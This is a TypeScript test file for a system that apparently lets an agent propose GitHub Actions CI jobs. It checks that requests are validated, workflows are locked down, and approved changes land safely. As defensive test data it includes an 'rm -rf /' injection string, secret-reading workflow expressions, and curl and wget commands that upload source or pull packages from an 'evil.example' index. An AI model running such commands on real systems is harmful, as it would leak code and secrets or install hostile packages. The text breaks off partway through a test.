import * as fs from "node:fs";
import catalogDoc from "../src/ci/catalog.json";
import * as path from "node:path";
import YAML from "yaml";
import { describe, expect, it } from "vitest";
import type { CheckRun, Pull, RequiredCheck } from "../src/build/pulls";
import { type ChangedFile, diffHash } from "../src/inbox/auto-merge";
import type { IssueComment } from "../src/inbox/github-issues";
import { approvedOverlay, ciHold, ciOnlyCovered, type CiItem, overlayNote, pendingCiItems, pushedHead, testedHead, withPending } from "../src/ci/hold";
import { changeRecord, ciChange, ciJobsItem, filesDiff, rerender } from "../src/ci/item";
import { type MainView, blobSha, commandFlags, coveredCiOnly, impostorChecks, planJobs, prFiles, renderedProblems } from "../src/ci/plan";
import { type CiChangeApi, ciBranch, ciTokenName, ciTokenProblems, closeOldCiPull, commitCiFiles, daysLeft, landCiChange } from "../src/ci/push";
import { Git } from "../src/git";
import { Children } from "../src/proc";
import { GIT_PATH, git, tmpdir } from "./helpers";
import { parseRequest } from "../src/ci/request";
import { checkName, commandsOf, readHeader, renderWorkflow, shellQuote, workflowPath } from "../src/ci/render";
import { CI_JOBS_HOW, buildTurn } from "../src/build/worker";
import { configChangesCheck, failedConfigChecks, specCiJobs } from "../src/readiness/checks";
import { modelReport } from "../src/schemas/agent-report";
import { isSecretName } from "../src/secrets";
import { FIXTURES } from "../scripts/render-ci-templates";

// F-026: the factory proposes CI jobs.

const SHA = "a".repeat(40);
const py = { language: "python", version: "3.12" };
const contract = { repo: "mesbot", job: "contract", action: "add", template: "test-command", params: { runtime: py, setup: [["pip", "install", "-r", "requirements-dev.txt"]], run: ["python", "-m", "pytest", "-m", "contract"] }, covers: ["tests/test_deploy.py", "AC-3"], reason: "Contract tests need Linux." };
const EMPTY: MainView = { workflows: [], checks: [], required: [] };

function rendered(raw: unknown): { path: string; content: string } {
  const q = parseRequest(raw);
  if (!q.ok || q.request.action === "remove") throw new Error(q.ok ? "remove" : q.error);
  return renderWorkflow(q.request);
}

describe("F-026 requests and templates (FR-1 to FR-3)", () => {
  it("AC-1: a valid request renders factory-<job>.yml with the engine's header and the job's check name", () => {
    const out = rendered(contract);
    expect(out.path).toBe(".github/workflows/factory-contract.yml");
    expect(readHeader(out.content)).toEqual({ template: "test-command", catalog: 3, job: "contract" });
    const doc = YAML.parse(out.content) as { jobs: Record<string, { name: string; steps: Array<{ run?: string }> }> };
    expect(doc.jobs["factory-contract"]!.name).toBe(checkName("contract"));
    expect(doc.jobs["factory-contract"]!.steps.map((s) => s.run).filter(Boolean)).toEqual(["pip install -r requirements-dev.txt", "python -m pytest -m contract"]);
  });

  it("AC-2: an unknown template, params that fail its schema, or a remove with params is refused with the reason", () => {
    expect(parseRequest({ ...contract, template: "docker-build" })).toMatchObject({ ok: false });
    const bad = parseRequest({ ...contract, params: { runtime: py } });
    expect(bad.ok).toBe(false);
    expect(!bad.ok && bad.error).toMatch(/params for test-command: run/);
    expect(parseRequest({ ...contract, action: "remove" })).toMatchObject({ ok: false, error: "a remove request takes no template or params" });
    expect(parseRequest({ ...contract, params: { ...contract.params, extra: 1 } }).ok).toBe(false);
  });

  it("AC-13: a named service comes from the catalog, pinned by digest, with its health check and connection env", () => {
    const out = rendered({ ...contract, job: "integration", params: { ...contract.params, services: ["mysql-8"], env: { MESBOT_TEST_MYSQL_HOST: "127.0.0.1" } } });
    const job = (YAML.parse(out.content) as { jobs: Record<string, { services: Record<string, { image: string; ports: string[]; options: string; env: Record<string, string> }>; env: Record<string, string> }> }).jobs["factory-integration"]!;
    expect(job.services.mysql8!.image).toMatch(/^mysql:8\.4\.\d+@sha256:[0-9a-f]{64}$/);
    expect(job.services.mysql8!.ports).toEqual(["3306:3306"]);
    expect(job.services.mysql8!.options).toMatch(/^--health-cmd "mysqladmin ping [^"]*" --health-interval/);
    // Every service's health command fits inside the double quotes the runner honours.
    for (const v of Object.values(catalogDoc.services)) if (typeof v === "object") expect((v as { health: string }).health).not.toContain('"');
    expect(job.env).toMatchObject({ FACTORY_MYSQL_HOST: "127.0.0.1", FACTORY_MYSQL_PORT: "3306", FACTORY_MYSQL_DATABASE: "factory_test", MESBOT_TEST_MYSQL_HOST: "127.0.0.1" });
    expect(parseRequest({ ...contract, params: { ...contract.params, services: ["postgres-16"] } })).toMatchObject({ ok: false });
    expect(parseRequest({ ...contract, params: { ...contract.params, services: ["mysql-8", "mysql-8"] } })).toMatchObject({ ok: false });
  });

  it("AC-14: env names that change how code loads, reserved prefixes, expressions, new lines and more than 20 names are refused", () => {
    const withEnv = (env: Record<string, string>) => parseRequest({ ...contract, params: { ...contract.params, env } });
    expect(withEnv({ MESBOT_TEST_MYSQL_HOST: "127.0.0.1" }).ok).toBe(true);
    for (const name of ["PATH", "NODE_OPTIONS", "PIP_INDEX_URL", "GITHUB_TOKEN", "RUNNER_TEMP", "FACTORY_MYSQL_HOST", "lower"]) expect(withEnv({ [name]: "x" }).ok).toBe(false);
    expect(withEnv({ A: "${{ secrets.X }}" }).ok).toBe(false);
    expect(withEnv({ A: "a\nb" }).ok).toBe(false);
    expect(withEnv(Object.fromEntries(Array.from({ length: 21 }, (_, i) => [`V${i}`, "1"]))).ok).toBe(false);
    // SR-14: a value is flagged like an argument.
    const q = parseRequest({ ...contract, params: { ...contract.params, env: { DB_URL: "mysql://example.invalid/db" } } });
    expect(q.ok && q.request.action !== "remove" && commandFlags(commandsOf(q.request))).toEqual(["mysql://example.invalid/db"]);
  });

  it("AC-15: a branch coverage gate reads branch-rate; without measure it reads line-rate", () => {
    const cov = { ...contract, job: "coverage", template: "coverage", params: { ...contract.params, report: "coverage.xml", min_percent: 65 } };
    const check = (raw: unknown) => (YAML.parse(rendered(raw).content) as { jobs: Record<string, { steps: Array<{ name: string; env?: Record<string, string> }> }> }).jobs["factory-coverage"]!.steps.find((x) => x.name === "Check coverage")!.env!;
    expect(check(cov)).toMatchObject({ MEASURE: "line", MIN_PERCENT: "65" });
    expect(check({ ...cov, params: { ...cov.params, measure: "branch" } })).toMatchObject({ MEASURE: "branch" });
    expect(check(cov).CHECK).toContain("kind + '-rate'");
  });

  it("AC-3: a path with .. or an absolute path is refused", () => {
    const cov = { ...contract, job: "cov", template: "coverage", params: { ...contract.params, report: "../out/coverage.xml", min_percent: 80 } };
    expect(parseRequest(cov).ok).toBe(false);
    expect(parseRequest({ ...cov, params: { ...cov.params, report: "/tmp/coverage.xml" } }).ok).toBe(false);
    expect(parseRequest({ ...cov, params: { ...cov.params, report: "reports/coverage.xml" } }).ok).toBe(true);
    expect(parseRequest({ ...contract, template: "semgrep", params: { configs: ["rules/../../x.yml"] } }).ok).toBe(false);
  });

  it("FR-3: an argument can't carry a GitHub expression or a new line, and is single-quoted for the shell", () => {
    expect(parseRequest({ ...contract, params: { ...contract.params, run: ["echo", "${{ github.event.issue.title }}"] } }).ok).toBe(false);
    expect(parseRequest({ ...contract, params: { ...contract.params, run: ["echo", "a\nb"] } }).ok).toBe(false);
    expect(shellQuote("it's; rm -rf /")).toBe(`'it'"'"'s; rm -rf /'`);
    expect(shellQuote("--cov=pkg")).toBe("--cov=pkg");
    expect(parseRequest({ ...contract, job: "Contract" }).ok).toBe(false);
  });

  it("AC-12: only the test engineer's report may carry ci_jobs", () => {
    const report = (role: string, body: Record<string, unknown>) => ({ schema: "agent-report/1.0", role, feature: "F-005", stage: "build", commit: SHA, outcome: "complete", summary: "ok", body });
    expect(modelReport("test-engineer").safeParse(report("test-engineer", { criteria_map: {}, tool_choices: [], ci_jobs: [contract] })).success).toBe(true);
    expect(modelReport("software-developer").safeParse(report("software-developer", { files_changed: [], spec_deviations: [], not_done: [], docs_updated: [], ci_jobs: [contract] })).success).toBe(false);
  });

  it("FR-1: the test engineer is told how to ask for a job and that it can't write .github/", () => {
    const facts = { feature: "F-005", title: "t", repo: "mesbot", branch: "b", worktree: "/w", spec: "s", folder: "f", version: 1, commit: SHA, stage: "build" };
    expect(buildTurn("test-engineer", facts)).toContain(CI_JOBS_HOW);
    expect(buildTurn("software-developer", facts)).not.toContain("`ci_jobs`");
    expect(CI_JOBS_HOW).toMatch(/can't write `.github\/`/);
  });

  it("FR-13 to FR-15: the test engineer is told about services with the catalog's values, env, measure and a boolean schedule", () => {
    expect(CI_JOBS_HOW).toContain("`services`");
    expect(CI_JOBS_HOW).toContain("`mysql-8` starts mysql:8.4.11");
    expect(CI_JOBS_HOW).toContain("FACTORY_MYSQL_HOST=127.0.0.1");
    expect(CI_JOBS_HOW).toContain("`env`");
    expect(CI_JOBS_HOW).toContain("`measure`");
    expect(CI_JOBS_HOW).toMatch(/`schedule` \(true or false, never a string/);
  });
});

describe("F-026 rendered workflows (FR-4, SR-1, SR-7, AC-4)", () => {
  it("AC-4: every fixture renders with only the allowed triggers, read-only permissions, no secrets, pinned actions, no kept credentials and no cache", () => {
    for (const raw of FIXTURES) {
      const out = rendered(raw);
      expect(renderedProblems(out.path, out.content), out.path).toEqual([]);
      const doc = YAML.parse(out.content) as Record<string, unknown>;
      expect(Object.keys(doc.on as object).every((t) => ["pull_request", "push", "workflow_dispatch", "schedule"].includes(t))).toBe(true);
      expect(doc.permissions).toEqual({ contents: "read" });
      expect(out.content).not.toMatch(/secrets\.|pull_request_target|cache:/);
    }
  });

  it("FR-4: the rule check catches a workflow that breaks a rule, whatever made it", () => {
    const out = rendered(contract);
    expect(renderedProblems(out.path, out.content.replace("contents: read", "contents: write"))).toContain(`${out.path} asks for more than contents: read`);
    expect(renderedProblems(out.path, out.content.replace("workflow_dispatch: {}", "pull_request_target: {}")).join(" ")).toMatch(/pull_request_target/);
    expect(renderedProblems(out.path, out.content.replace(/checkout@[0-9a-f]{40}/, "checkout@v4")).join(" ")).toMatch(/isn't pinned/);
    expect(renderedProblems(out.path, out.content.replace("persist-credentials: false", "persist-credentials: true")).join(" ")).toMatch(/credentials kept/);
    expect(renderedProblems(out.path, out.content.replace("    timeout-minutes: 30\n", "")).join(" ")).toMatch(/no timeout/);
    expect(renderedProblems(out.path, out.content.replace("python -m pytest -m contract", "python -m pytest -m contract ${{ secrets.TOKEN }}"))).toContain(`${out.path} reads a secret`);
    expect(renderedProblems(out.path, out.content.replace("python -m pytest -m contract", "echo ${{ toJSON(secrets) }}"))).toContain(`${out.path} reads a secret`);
  });

  it("mesbot N-0006: a Semgrep ruleset file named secrets.yml is not a secret read", () => {
    const out = rendered({ repo: "mesbot", job: "static-analysis", action: "add", template: "semgrep", params: { configs: ["tests/semgrep/python.yml", "tests/semgrep/secrets.yml"] }, covers: [], reason: "Vendored rulesets." });
    expect(out.content).toContain("tests/semgrep/secrets.yml");
    expect(renderedProblems(out.path, out.content)).toEqual([]);
  });

  it("SR-12: a schedule is opt-in for tests and shown with its timeout", () => {
    const fuzz = rendered({ ...contract, job: "fuzz", params: { ...contract.params, schedule: true, timeout_minutes: 90 } });
    expect((YAML.parse(fuzz.content) as { on: { schedule?: unknown } }).on.schedule).toBeDefined();
    expect((YAML.parse(rendered(contract).content) as { on: { schedule?: unknown } }).on.schedule).toBeUndefined();
  });
});

describe("F-026 planning against main (FR-5, FR-6, SR-6, SR-8)", () => {
  it("AC-5: update of a workflow the engine didn't render is refused; add of an existing factory job asks for update", () => {
    const hand: MainView = { ...EMPTY, workflows: [{ path: workflowPath("contract"), text: "name: x\non: push\njobs: {}\n" }] };
    expect(planJobs([{ ...contract, action: "update" }], "mesbot", hand).refused[0]!.why).toMatch(/wasn't rendered by the engine/);
    const mine: MainView = { ...EMPTY, workflows: [rendered(contract)].map((w) => ({ path: w.path, text: w.content })) };
    expect(planJobs([contract], "mesbot", mine).refused[0]!.why).toMatch(/ask for update/);
    expect(planJobs([{ ...contract, action: "update" }], "mesbot", mine).unchanged[0]!.why).toMatch(/already what this update asks for/);
    const changed = planJobs([{ ...contract, action: "update", params: { ...contract.params, run: ["pytest"] } }], "mesbot", mine);
    expect(changed.jobs[0]!.file.before).toBe(mine.workflows[0]!.text);
    expect(planJobs([{ repo: "mesbot", job: "gone", action: "remove", reason: "x" }], "mesbot", mine).refused[0]!.why).toMatch(/nothing to remove/);
  });

  it("AC-6, SR-8: a job can't take a check name another workflow, app or required check already has", () => {
    const other: MainView = { ...EMPTY, workflows: [{ path: ".github/workflows/ci.yml", text: "jobs:\n  a:\n    name: factory-contract\n" }] };
    expect(planJobs([contract], "mesbot", other).refused[0]!.why).toBe("a check named factory-contract already exists on main");
    expect(planJobs([contract], "mesbot", { ...EMPTY, checks: ["factory-contract"] }).refused).toHaveLength(1);
    expect(planJobs([contract], "mesbot", { ...EMPTY, required: ["factory-contract"] }).refused).toHaveLength(1);
    expect(planJobs([contract], "mesbot", EMPTY).jobs).toHaveLength(1);
  });

  it("SR-8: stage 9 finds a factory-* check that a workflow the engine didn't render reports", () => {
    const own = rendered(contract);
    const copied = { path: ".github/workflows/copy.yml", text: own.content };
    const main: MainView = { ...EMPTY, workflows: [{ path: own.path, text: own.content }, { path: ".github/workflows/ci.yml", text: "jobs:\n  a:\n    name: factory-unit\n  b: {}\n" }, copied] };
    expect(impostorChecks(main)).toEqual(["factory-unit", "factory-contract"]);
    expect(impostorChecks({ workflows: [{ path: own.path, text: own.content }] })).toEqual([]);
  });

  it("refuses a request for another repo or the same job twice", () => {
    expect(planJobs([{ ...contract, repo: "other" }], "mesbot", EMPTY).refused[0]!.why).toMatch(/builds in repo mesbot/);
    expect(planJobs([contract, contract], "mesbot", EMPTY).refused[0]!.why).toMatch(/twice/);
  });

  it("SR-6: network tools, addresses and other package indexes are flagged, and the item recommends Reject", () => {
    expect(commandFlags([["pip", "install", "--index-url", "https://evil.example/simple", "x"]])).toEqual(expect.arrayContaining(["--index-url", "https://evil.example/simple"]));
    expect(commandFlags([["bash", "-c", "curl -d @src x"]])).toContain("curl");
    expect(commandFlags([["/usr/bin/wget", "x"]])).toContain("/usr/bin/wget");
    expect(commandFlags([contract.params.run, ...contract.params.setup])).toEqual([]);
    const plan = planJobs([{ ...contract, params: { ...contract.params, run: ["curl", "-T", "src.tgz", "http://x"] } }], "mesbot", EMPTY);
    const item = ciJobsItem({ feature: "F-005", repo: "o/mesbot", jobs: plan.jobs, record: "ci/F-005/0123456789abcdef.json", diff: "0".repeat(64), key: "k" });
    expect((item.sections.Recommendation![0] as { engine: string }).engine).toMatch(/^Reject/);
    expect(JSON.stringify(item.sections.Risks)).toContain("could send the code out");
  });
});

describe("F-026 the hygiene item and its approval (FR-7, FR-8)", () => {
  const plan = planJobs([contract, { repo: "mesbot", job: "secrets", action: "add", template: "gitleaks", params: {}, reason: "Spec asks for a secret scan." }], "mesbot", EMPTY);
  const rec = changeRecord("F-005", "o/mesbot", SHA, plan.jobs);

  it("AC-1, FR-7: one hygiene item with every file, the reason as quoted data, and the diff hash as its approval", () => {
    const item = ciJobsItem({ feature: "F-005", repo: "o/mesbot", jobs: plan.jobs, record: "ci/F-005/x.json", diff: rec.diff, key: "k" });
    expect(item.kind).toBe("hygiene");
    expect(item.effect).toMatchObject({ type: "ci_jobs", feature: "F-005", repo: "o/mesbot", diff: rec.diff });
    expect(item.sections.Reason).toEqual([expect.objectContaining({ author: "the test engineer" }), expect.objectContaining({ author: "the test engineer" })]);
    expect(JSON.stringify(item.sections.Diff)).toContain("factory-secrets");
    expect((item.sections.Recommendation![0] as { engine: string }).engine).toMatch(/^Approve.*mark `factory-contract`, `factory-secrets` required/);
    expect(ciChange.parse(rec)).toEqual(rec);
  });

  it("FR-7: the hash is what GitHub reports for the PR's files: git blob ids, added or modified or removed", () => {
    expect(blobSha("hello\n")).toBe("ce013625030ba8dba906f756967f9e9ca394464a");
    const files = prFiles([{ path: "a.yml", content: "x\n", before: null }, { path: "b.yml", content: "y\n", before: "z\n" }, { path: "c.yml", content: null, before: "w\n" }]);
    expect(files.map((f) => f.status)).toEqual(["added", "modified", "removed"]);
    expect(filesDiff(rec.files)).toBe(rec.diff);
  });

  class Api implements CiChangeApi {
    pushed: Array<{ branch: string; files: unknown }> = [];
    merged: number[] = [];
    posted: string[] = [];
    pr: Pull | null = null;
    filesOnPr: ChangedFile[] = prFiles(rec.files);
    green = true;
    adminOk = false;
    workflowOk = true;
    expiry: Date | null = new Date(Date.now() + 20 * 86_400_000);
    async tokenExpiry() { return this.expiry; }
    async mainHead() { return SHA; }
    async pushFiles(_r: string, _b: string, branch: string, files: unknown) { this.pushed.push({ branch, files }); return "b".repeat(40); }
    async adminRefused() { return !this.adminOk; }
    async workflowWriteAllowed() { return this.workflowOk; }
    async reachableRepos() { return [{ name: "o/mesbot", private: true }, { name: "o/public", private: false }]; }
    async findPull() { return this.pr; }
    async createPull(_r: string, p: { head: string }) { this.pr = { number: 9, nodeId: "n", state: "open", draft: true, merged: false, mergeCommit: null, mergedBy: "", head: { sha: "b".repeat(40), ref: p.head, repo: "o/mesbot" }, url: "" }; return this.pr; }
    async markReady() { this.pr = { ...this.pr!, draft: false }; }
    async pull() { return this.pr!; }
    async files() { return this.filesOnPr; }
    async requiredChecks(): Promise<RequiredCheck[]> { return [{ context: "ci", integrationId: null }]; }
    async checkRuns(): Promise<CheckRun[]> { return [{ name: "ci", status: this.green ? "completed" : "in_progress", conclusion: this.green ? "success" : null, appId: 15368, headSha: "b".repeat(40), summary: "" }]; }
    async merge(_r: string, n: number) { this.merged.push(n); return true; }
    async comment(_r: string, _n: number, body: string) { this.posted.push(body); return 1; }
    async updatePull() {}
    async closePull() {}
    async comments(): Promise<IssueComment[]> { return []; }
  }

  it("SR-12: an approved removal is pushed on hygiene/<item>, opened, marked ready and merged once green", async () => {
    const api = new Api();
    api.green = false;
    const first = await landCiChange(api, { itemId: "H-0400", change: rec, approvedDiff: rec.diff, title: "CI", body: "b" });
    expect(first).toMatchObject({ state: "waiting", pr: 9 });
    expect(api.pushed).toEqual([{ branch: ciBranch("H-0400"), files: rec.files }]);
    api.green = true;
    expect(await landCiChange(api, { itemId: "H-0400", change: rec, approvedDiff: rec.diff, title: "CI", body: "b" })).toMatchObject({ state: "merged", pr: 9 });
    expect(api.pushed).toHaveLength(1);
    expect(api.merged).toEqual([9]);
  });

  it("AC-7: when the PR's files differ from the approved diff, nothing is merged and the PR says so", async () => {
    const api = new Api();
    api.filesOnPr = [{ filename: ".github/workflows/factory-contract.yml", status: "added", sha: "c".repeat(40) }];
    expect(await landCiChange(api, { itemId: "H-0400", change: rec, approvedDiff: rec.diff, title: "CI", body: "b" })).toMatchObject({ state: "refused" });
    expect(api.merged).toEqual([]);
    expect(api.posted[0]).toContain("differ from the ones approved in H-0400");
  });

  it("FR-7: a change record that no longer hashes to the approval lands nothing", async () => {
    const api = new Api();
    const tampered = { ...rec, files: rec.files.map((f, i) => (i === 0 ? { ...f, content: `${f.content}# more\n` } : f)) };
    expect(await landCiChange(api, { itemId: "H-0400", change: tampered, approvedDiff: rec.diff, title: "CI", body: "b" })).toMatchObject({ state: "refused" });
    expect(api.pushed).toEqual([]);
  });

  it("AC-8, SR-3, SR-9: the CI token is checked: fine-grained, no outside private repo, no Administration, workflow write works", async () => {
    const api = new Api();
    expect(await ciTokenProblems(api, ["o/mesbot"], "o/mesbot", "github_pat_x")).toEqual([]);
    api.workflowOk = false;
    api.adminOk = true;
    const problems = await ciTokenProblems(api, ["o/other"], "o/mesbot", "ghp_classic");
    expect(problems.join(" | ")).toMatch(/isn't a fine-grained token.*outside the project.*Administration access.*can't write workflow files/);
  });

  it("SR-3, SR-5: the CI token must expire, in 30 days or less", async () => {
    const api = new Api();
    const now = new Date("2026-11-28T00:00:00Z");
    api.expiry = new Date("2026-12-29T00:00:00Z");
    expect(await ciTokenProblems(api, ["o/mesbot"], "o/mesbot", "github_pat_x", now)).toEqual([]);
    api.expiry = new Date("2027-02-26T00:00:00Z");
    expect((await ciTokenProblems(api, ["o/mesbot"], "o/mesbot", "github_pat_x", now)).join()).toContain("expires in 90 days; give it 30 days or less");
    api.expiry = null;
    expect((await ciTokenProblems(api, ["o/mesbot"], "o/mesbot", "github_pat_x", now)).join()).toContain("never expires");
    expect(daysLeft(new Date("2026-12-03T12:00:00Z"), now)).toBe(5);
  });

  it("SR-2: the CI token is read in src/ci/push.ts only", () => {
    const src = path.join(__dirname, "..", "src");
    const hits: string[] = [];
    const walk = (dir: string) => {
      for (const e of fs.readdirSync(dir, { withFileTypes: true })) {
        const p = path.join(dir, e.name);
        if (e.isDirectory()) walk(p);
        else if (/\.tsx?$/.test(e.name) && /ciTokenName\(|`ci-token\//.test(fs.readFileSync(p, "utf8"))) hits.push(path.relative(src, p).replace(/\\/g, "/"));
      }
    };
    walk(src);
    expect(hits).toEqual(["ci/push.ts"]);
    expect(ciTokenName("mesbot", "Technophile77")).toBe("ci-token/mesbot/technophile77");
    expect(isSecretName("ci-token/mesbot/technophile77")).toBe(true);
  });
});

describe("F-026 the pull request waits for its CI jobs (FR-9 to FR-11, SR-10, OQ-3)", () => {
  const rec = changeRecord("F-005", "o/mesbot", SHA, planJobs([contract], "mesbot", EMPTY).jobs);
  const ciOnly = [{ test: "tests/test_deploy.py" }];
  const item = (status: string, landed = false): CiItem => ({ id: "H-0400", status, change: rec, landed });
  const base = { ciOnly, required: [], specJobs: [], mainJobs: [] };

  it("AC-9, AC-16: an open item, or an approved one not on the feature branch yet, keeps the PR waiting; approved ones are landed", () => {
    expect(ciHold({ ...base, items: [item("open")] })).toMatchObject({ kind: "wait", land: [] });
    expect(ciHold({ ...base, items: [item("approved")] })).toMatchObject({ kind: "wait", land: ["H-0400"], why: "H-0400 is approved and its files aren't on the feature branch yet" });
  });

  it("OQ-3 A, FR-9: once committed, a job that runs CI-only tests counts only when the owner made its check required", () => {
    expect(ciHold({ ...base, items: [item("approved", true)] })).toEqual({ kind: "mark_required", why: expect.stringContaining("factory-contract"), checks: ["factory-contract"] });
    expect(ciHold({ ...base, required: ["factory-contract"], items: [item("approved", true)] })).toEqual({ kind: "none" });
    expect(ciHold({ ...base, ciOnly: [], items: [item("approved", true)] })).toEqual({ kind: "none" });
  });

  it("AC-10: a rejected item that leaves CI-only tests with no job puts the feature to the owner; a withdrawn one doesn't", () => {
    expect(ciHold({ ...base, items: [item("rejected")] })).toMatchObject({ kind: "stuck", why: expect.stringContaining("tests/test_deploy.py") });
    expect(ciHold({ ...base, items: [item("closed")] })).toEqual({ kind: "none" });
    expect(ciHold({ ...base, required: ["factory-contract"], items: [item("rejected"), { ...item("approved", true), id: "H-0401" }] })).toEqual({ kind: "none" });
  });

  it("AC-11: a spec's CI job row doesn't fail the readiness gate, and stage 9 waits until that job is on main", () => {
    const spec = [
      "## 7. Dependencies", "", "### Configuration changes needed before implementation", "",
      "| Id | Change | Check | Status |", "|---|---|---|---|",
      "| C-1 | Contract tests in CI | ci job mesbot/contract | Pending |",
      "| C-2 | Developer may write deploy.sh | software-developer may write deploy.sh | Applied |", "",
      "## 8. Assumptions",
    ].join("\n");
    expect(configChangesCheck(spec).passed).toBe(true);
    expect(failedConfigChecks(spec, () => ({ allow: ["deploy.sh"], deny: [] }) as never)).toEqual([]);
    expect(specCiJobs(spec, "mesbot")).toEqual(["contract"]);
    expect(ciHold({ ...base, ciOnly: [], specJobs: ["contract"], items: [] })).toMatchObject({ kind: "stuck" });
    expect(ciHold({ ...base, ciOnly: [], specJobs: ["contract"], mainJobs: ["contract"], items: [] })).toEqual({ kind: "none" });
  });

  it("mesbot D-0069: a job that covers an AC id covers that AC's tests, so a rejected request naming the files leaves nothing orphaned", () => {
    const byAc: CiItem = { id: "H-0401", status: "approved", landed: true, change: { ...rec, jobs: rec.jobs.map((j) => ({ ...j, covers: ["AC-03"] })) } };
    const criteria = { "AC-03": ["tests/test_deploy.py::test_lock"], "AC-04": ["tests/other.py::test_x"] };
    expect(ciHold({ ...base, items: [item("rejected"), byAc] })).toMatchObject({ kind: "stuck" });
    expect(ciHold({ ...base, criteria, required: ["factory-contract"], items: [item("rejected"), byAc] })).toEqual({ kind: "none" });
    expect(ciHold({ ...base, criteria, items: [item("rejected"), byAc] })).toMatchObject({ kind: "mark_required", checks: ["factory-contract"] });
    expect(ciOnlyCovered([{ ...byAc, status: "open", landed: false }], ciOnly, criteria)).toBe(true);
    expect(coveredCiOnly(["AC-04"], ciOnly, criteria)).toEqual([]);
    expect(coveredCiOnly(["tests/test_deploy.py"], [{ test: "tests/test_deploy.py::test_lock" }])).toEqual(["tests/test_deploy.py::test_lock"]);
    expect(coveredCiOnly(["toString"], ciOnly, criteria)).toEqual([]);
  });

  it("SR-10: CI-only tests stay pending while a live request covers every one of them", () => {
    expect(ciOnlyCovered([item("open")], ciOnly)).toBe(true);
    expect(ciOnlyCovered([item("rejected")], ciOnly)).toBe(false);
    expect(ciOnlyCovered([item("open")], [...ciOnly, { test: "tests/other.py" }])).toBe(false);
  });
});

describe("F-026 v5: approved jobs land in the feature's pull request (FR-8, FR-16, AC-16, AC-17)", () => {
  const plan = planJobs([contract], "mesbot", EMPTY);
  const rec = changeRecord("F-005", "o/mesbot", SHA, plan.jobs);

  function repo() {
    const dir = tmpdir();
    git(dir, "init", "-q", "-b", "main");
    git(dir, "-c", "user.name=t", "-c", "user.email=t@x", "commit", "-q", "--allow-empty", "-m", "base");
    fs.writeFileSync(path.join(dir, "app.py"), "print(1)\n");
    git(dir, "add", "app.py");
    git(dir, "-c", "user.name=t", "-c", "user.email=t@x", "commit", "-q", "-m", "feature work");
    git(dir, "branch", "feature/F-005");
    const g = new Git({ gitPath: GIT_PATH, homeDir: path.join(dir, ".h"), children: new Children() });
    return { dir, g, head: git(dir, "rev-parse", "feature/F-005"), index: path.join(dir, ".ci.index") };
  }

  it("AC-16: one commit on the feature branch adds exactly the approved files, and a second call commits nothing", async () => {
    const r = repo();
    const o = { itemId: "H-0002", change: rec, approvedDiff: rec.diff, branch: "feature/F-005", head: r.head, indexFile: r.index, identity: { name: "Owner", email: "1+o@users.noreply.github.com" } };
    const c = await commitCiFiles(r.g, r.dir, o);
    expect(c).toMatchObject({ state: "committed", from: r.head, already: false });
    const sha = (c as { sha: string }).sha;
    expect(git(r.dir, "rev-parse", "feature/F-005")).toBe(sha);
    expect(git(r.dir, "rev-parse", `${sha}^`)).toBe(r.head);
    expect(git(r.dir, "diff-tree", "--no-commit-id", "--name-status", "-r", r.head, sha)).toBe("A\t.github/workflows/factory-contract.yml");
    expect(git(r.dir, "show", `${sha}:.github/workflows/factory-contract.yml`) + "\n").toBe(rec.files[0]!.content);
    expect(git(r.dir, "log", "-1", "--format=%an|%s|%b", sha)).toMatch(/^Owner\|CI jobs contract for F-005\|.*approved by the owner in H-0002/);
    expect(fs.existsSync(r.index)).toBe(false);
    expect(await commitCiFiles(r.g, r.dir, { ...o, head: sha })).toEqual({ state: "committed", sha, from: sha, already: true });
    expect(git(r.dir, "rev-list", "--count", "feature/F-005")).toBe("3");
  });

  it("FR-8, SR-2: nothing is committed when the branch moved, the record changed, or a file is outside factory-*.yml", async () => {
    const r = repo();
    const o = { itemId: "H-0002", change: rec, approvedDiff: rec.diff, branch: "feature/F-005", head: "f".repeat(40), indexFile: r.index };
    expect(await commitCiFiles(r.g, r.dir, o)).toMatchObject({ state: "refused", why: expect.stringContaining("not the ffff") });
    const tampered = { ...rec, files: rec.files.map((f) => ({ ...f, content: `${f.content}# more\n` })) };
    expect(await commitCiFiles(r.g, r.dir, { ...o, head: r.head, change: tampered })).toMatchObject({ state: "refused" });
    const files = [{ path: ".github/workflows/ci.yml", content: "x\n", before: null }];
    const outside = { ...rec, files, diff: filesDiff(files) };
    expect(await commitCiFiles(r.g, r.dir, { ...o, head: r.head, change: outside, approvedDiff: outside.diff })).toMatchObject({ state: "refused", why: expect.stringContaining(".github/workflows/ci.yml") });
    expect(git(r.dir, "rev-parse", "feature/F-005")).toBe(r.head);
  });

  it("AC-16: an item approved before v5 with an open hygiene/<item> PR has that PR closed with a comment", async () => {
    const pr: Pull = { number: 40, nodeId: "n", state: "open", draft: false, merged: false, mergeCommit: null, mergedBy: "", head: { sha: SHA, ref: "hygiene/H-0002", repo: "o/mesbot" }, url: "" };
    const seen: string[] = [];
    const api = {
      findPull: async (_r: string, branch: string) => (seen.push(`find ${branch}`), pr),
      comment: async (_r: string, n: number, body: string) => (seen.push(`comment ${n} ${body}`), 1),
      closePull: async (_r: string, n: number) => void seen.push(`close ${n}`),
    };
    expect(await closeOldCiPull(api, { itemId: "H-0002", repo: "o/mesbot", feature: "F-005", branch: "feature/F-005" })).toBe(40);
    expect(seen[0]).toBe("find hygiene/H-0002");
    expect(seen[1]).toMatch(/^comment 40 The files approved in H-0002 were committed to F-005's branch `feature\/F-005`/);
    expect(seen[2]).toBe("close 40");
    pr.state = "closed";
    expect(await closeOldCiPull(api, { itemId: "H-0002", repo: "o/mesbot", feature: "F-005", branch: "feature/F-005" })).toBeNull();
  });

  it("AC-16: the CI commit moves the PR's head, and the tests that passed below it still hold", () => {
    const ev = [
      { action: "passed", commit: "a" }, { action: "opened", head: "a" },
      { action: "ci_committed", head: "b", from: "a" },
    ];
    expect(pushedHead(ev)).toBe("b");
    expect(testedHead(ev)).toBe("b");
    expect(testedHead([{ action: "passed", commit: "a" }, { action: "ci_committed", head: "c", from: "x" }])).toBe("a");
    expect(pushedHead([{ action: "opened", head: "a" }])).toBe("a");
  });

  it("v5: a request to update a job approved earlier but not on main yet plans against that job's files", () => {
    const update = { ...contract, action: "update", params: { ...contract.params, run: ["python", "-m", "pytest", "-m", "contract", "-x"] } };
    expect(planJobs([update], "mesbot", EMPTY).refused[0]!.why).toContain("isn't on main");
    const pending = withPending(EMPTY, [{ id: "H-0002", status: "approved", change: rec, landed: false }], "o/mesbot");
    const plan = planJobs([update], "mesbot", pending);
    expect(plan.refused).toEqual([]);
    expect(plan.jobs[0]!.file.before).toBe(rec.files[0]!.content);
    // N-0004: the same request again names the approval, not main.
